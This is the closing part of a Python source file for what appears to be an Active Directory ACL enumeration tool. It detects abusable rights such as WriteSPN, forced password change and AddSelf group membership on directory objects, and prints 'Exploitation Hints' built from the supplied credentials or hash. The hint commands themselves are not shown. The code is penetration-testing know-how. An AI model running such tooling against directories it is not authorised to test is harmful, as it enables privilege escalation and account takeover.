                                is_hash = True if args.hash else False
                                for right in rights:
                                    hints = get_exploitation_hint(right, target_name, obj_type, args.domain, args.dc_ip, args.username, args.hash if args.hash else args.password, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                                    if hints:
                                        for name, cmd in hints:
                                            unique_hints[(name, cmd)] = None

                                if unique_hints:
                                    exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                                    exploit_panel.add_column(no_wrap=True)
                                    for name, cmd in unique_hints:
                                        exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                        for line in cmd.splitlines():
                                            exploit_panel.add_row(f"      [dim]{line.strip()}[/dim]")
                                        exploit_panel.add_row("") 
                                    ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                                
                                entry_found = True
                                ace_found = True


                #WriteSPN detection
                            if ace['AceType'] in [ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE]:
                                # Using ACE_OBJECT_TYPE_PRESENT instead of ADS_FLAG_OBJECT_TYPE_PRESENT
                                if ace['Ace']['Flags'] & ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT:
                                    try:
                                        obj_guid = UUID(bytes_le=ace['Ace']['ObjectType'])
                                        if obj_guid == SPN_GUID:
                                            src = "DIRECT" if trustee_sid == victim_sid else "VIA GROUP"
                                            via = all_victim_sids[trustee_sid]
                                            
                                            rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                                            rights_table.add_column("Property", style="bold cyan")
                                            rights_table.add_column("Value", style="white")
                                            
                                            rights_table.add_row("Rights", "WriteSPN")
                                            rights_table.add_row("Mask", hex(mask))
                                            rights_table.add_row("Via", f"{via} ({src})")
                                            
                                            ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]ACE Found[/bold green]", border_style="green"))
                
                                            auth_val = args.hash if args.hash else args.password
                                            is_hash = True if args.hash else False
                                            hints = get_exploitation_hint("WriteSPN", target_name, obj_type, args.domain, args.dc_ip, args.username, auth_val, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                                            
                                            if hints:
                                                exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                                                exploit_panel.add_column(no_wrap=True)
                                                for name, cmd in hints:
                                                    exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                                    exploit_panel.add_row(f"      [dim]{cmd}[/dim]")
                                                    exploit_panel.add_row("") 
                                                ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                                            
                                            entry_found = True
                                            ace_found = True
                                    except Exception:
                                        pass
                            #WriteSPN detection end
                            #forcechangepassword detection
                            if ace['AceType'] in [ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE]:
                                if ace['Ace']['Flags'] & ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT:
                                    try:
                                        obj_guid = UUID(bytes_le=ace['Ace']['ObjectType'])
                                        if obj_guid == User_Force_Change_Password:
                                            src = "DIRECT" if trustee_sid == victim_sid else "VIA GROUP"
                                            via = all_victim_sids[trustee_sid]
                                            
                                            rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                                            rights_table.add_column("Property", style="bold cyan")
                                            rights_table.add_column("Value", style="white")
                                            
                                            rights_table.add_row("Rights", "User_Force_Change_Password")
                                            rights_table.add_row("Mask", hex(mask))
                                            rights_table.add_row("Via", f"{via} ({src})")
                                            
                                            ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]ACE Found[/bold green]", border_style="green"))
                
                                            auth_val = args.hash if args.hash else args.password
                                            is_hash = True if args.hash else False
                                            hints = get_exploitation_hint("User_Force_Change_Password", target_name, obj_type, args.domain, args.dc_ip, args.username, auth_val, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                                            
                                            if hints:
                                                exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                                                exploit_panel.add_column(no_wrap=True)
                                                for name, cmd in hints:
                                                    exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                                    exploit_panel.add_row(f"      [dim]{cmd}[/dim]")
                                                    exploit_panel.add_row("") 
                                                ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                                            
                                            entry_found = True
                                            ace_found = True
                                    except Exception:
                                        pass
                            # Addself detection
                            if ace['AceType'] in [ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE]:
                                if ace['Ace']['Flags'] & ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT:
                                    try:
                                        obj_guid = UUID(bytes_le=ace['Ace']['ObjectType'])
                                        if obj_guid == Self_Membership:
                                            src = "DIRECT" if trustee_sid == victim_sid else "VIA GROUP"
                                            via = all_victim_sids[trustee_sid]
                                            
                                            rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                                            rights_table.add_column("Property", style="bold cyan")
                                            rights_table.add_column("Value", style="white")
                                            
                                            rights_table.add_row("Rights", "AddSelf (Self-Membership)")
                                            rights_table.add_row("Mask", hex(mask))
                                            rights_table.add_row("Via", f"{via} ({src})")
                                            
                                            ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]ACE Found[/bold green]", border_style="green"))
                
                                            auth_val = args.hash if args.hash else args.password
                                            is_hash = True if args.hash else False
                                            hints = get_exploitation_hint("AddSelf (Self-Membership)", target_name, obj_type, args.domain, args.dc_ip, args.username, auth_val, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                                            
                                            if hints:
                                                exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                                                exploit_panel.add_column(no_wrap=True)
                                                for name, cmd in hints:
                                                    exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                                    exploit_panel.add_row(f"      [dim]{cmd}[/dim]")
                                                    exploit_panel.add_row("") 
                                                ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                                            
                                            entry_found = True
                                            ace_found = True
                                    except Exception:
                                        pass
                            # specialized AddSelf bit check removed and merged into generic logic below to avoid mutual exclusivity
                            # GMSA
                            #if not ace_found and obj_type == "gmsa":
                            #if not ace_found and ace['AceType'] == ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE:
                                #if ace['AceType'] == ACCESS_ALLOWED_OBJECT_ACE.ACE_TYPE:
                                    #if ace['Ace']['Flags'] & ACCESS_ALLOWED_OBJECT_ACE.ACE_OBJECT_TYPE_PRESENT:
                                        #try:
                                            #obj_guid = UUID(bytes_le=ace['Ace']['ObjectType'])
                                    #print("-" * 20)
                
                                    #found = True
                                    #continue
                            #if ace['AceType'] == 
                            if not ace_found:
                                rights = list(dict.fromkeys(decode_mask(mask))) # Deduplicate while preserving order
                                if obj_type == "group" and (mask & 0x00000008):
                                    if "AddSelf(Self-Membership) - via SELF bit" not in rights:
                                        rights.append("AddSelf(Self-Membership) - via SELF bit")
                                if rights:
                                    src = "DIRECT" if trustee_sid == victim_sid else "VIA GROUP"
                                    via = all_victim_sids[trustee_sid]
                
                                    # Create rights table
                                    rights_table = Table(box=ROUNDED, show_header=False, show_edge=False, pad_edge=False)
                                    rights_table.add_column("Property", style="bold cyan")
                                    rights_table.add_column("Value", style="white")
                                    
                                    rights_table.add_row("Rights", ", ".join(rights))
                                    rights_table.add_row("Mask", hex(mask))
                                    rights_table.add_row("Via", f"{via} ({src})")
                                    
                                    ace_node = user_tree.add(Panel(rights_table, title=f"[bold green]ACE Found[/bold green]", border_style="green"))
                
                                    auth_val = args.hash if args.hash else args.password
                                    unique_hints = {}
                                    is_hash = True if args.hash else False
                                    for r in rights:
                                        hints = get_exploitation_hint(r, target_name, obj_type, args.domain, args.dc_ip, args.username, auth_val, dc_fqdn, target_fqdn, is_hash, gpo_id=gpo_id, kerberos=getattr(args, 'kerberos', False))
                                        if hints:
                                            for name, cmd in hints:
                                                unique_hints[(name, cmd)] = None
                
                                    if unique_hints:
                                        exploit_panel = Table(box=rich_box.MINIMAL, show_header=False, pad_edge=False)
                                        exploit_panel.add_column(no_wrap=True)
                                        for name, cmd in unique_hints:
                                            exploit_panel.add_row(f"[bold red][!][/bold red] [bold white]{name}[/bold white]")
                                            for line in cmd.splitlines():
                                                exploit_panel.add_row(f"      [dim]{line.strip()}[/dim]")
                                            exploit_panel.add_row("") 
                                        ace_node.add(Panel(exploit_panel, title="[bold red]Exploitation Hints[/bold red]", border_style="red"))
                
                                    entry_found = True
                                    ace_found = True
            except Exception:
                pass
        
        if entry_found:
            console.print(user_tree)
            console.print("")
            found = True
        #except Exception:
            #continue
    if not found:
        console.print(f"[bold red][-] No interesting ACL found[/bold red]")
                    #if (mask & GENERIC_ALL) or (mask & FULL_CONTROL_AD):
                        #print(f"Victim ({args.username}) has GENERIC_ALL on: {target_name}")
                        #print(f"Access Mask: {hex(mask)}")
                        #found_any = True
            #except:
                #continue
    #if not found_any:
        #print('nothing')
if __name__ == "__main__":
    main()
